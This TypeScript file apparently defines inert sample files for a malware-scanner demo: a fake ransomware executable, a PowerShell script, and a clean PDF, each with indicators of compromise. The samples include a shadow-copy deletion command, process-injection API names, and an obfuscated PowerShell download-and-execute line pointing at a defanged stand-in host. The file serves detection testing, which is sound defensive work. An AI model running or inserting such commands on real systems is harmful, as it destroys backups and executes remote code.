export interface SampleDef {
  id: string
  name: string
  mime: string
  targetSize: number
  detections: number
  content: string
  iocs: string[]
  hint: string
}

// Contenido 100% inerte (texto). Solo contiene cadenas que activan las reglas heurísticas.
export const SAMPLES: SampleDef[] = [
  {
    id: 'exe',
    name: 'factura_urgente.exe',
    mime: 'application/x-msdownload',
    targetSize: 184_320,
    detections: 48,
    content:
      'MZ\u0090\u0000 NEOFASA-SAMPLE (inerte). This program cannot be run in DOS mode.\nUPX0 UPX1 UPX!\nVirtualAlloc WriteProcessMemory CreateRemoteThread\nvssadmin delete shadows /all /quiet\nYOUR FILES HAVE BEEN ENCRYPTED .encrypted\n',
    iocs: ['ip:203.0.113.47 (C2 simulado, TEST-NET-3)', 'url:hxxp://pay-invoice-secure[.]example[.]invalid/drop.bin', 'mutex:Global\\NFSA_LOCK_7731'],
    hint: 'Ransomware empaquetado',
  },
  {
    id: 'ps1',
    name: 'payload_ps1.ps1',
    mime: 'text/plain',
    targetSize: 6_144,
    detections: 37,
    content:
      '# NEOFASA-SAMPLE (inerte)\npowershell -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA\n$b=[Convert]::FromBase64String($x); IEX ($c.DownloadString("hxxp://cdn-sync[.]example[.]invalid/s.ps1"))\n',
    iocs: ['ip:198.51.100.23 (C2 simulado, TEST-NET-2)', 'url:hxxp://cdn-sync[.]example[.]invalid/s.ps1'],
    hint: 'PowerShell ofuscado',
  },
  {
    id: 'pdf',
    name: 'reporte_q4.pdf',
    mime: 'application/pdf',
    targetSize: 92_160,
    detections: 2,
    content: '%PDF-1.7\n% NEOFASA-SAMPLE (inerte)\n1 0 obj << /Type /Catalog /Pages 2 0 R >> endobj\nReporte financiero Q4 - documento de texto plano.\n%%EOF\n',
    iocs: [],
    hint: 'Documento limpio',
  },
]

export function sampleBytes(s: SampleDef): Uint8Array {
  const enc = new TextEncoder()
  const head = enc.encode(s.content)
  const pad = enc.encode('NEOFASA-SAMPLE-PAD ')
  const out = new Uint8Array(s.targetSize)
  out.set(head, 0)
  for (let i = head.length; i < out.length; i++) out[i] = pad[i % pad.length]
  return out
}
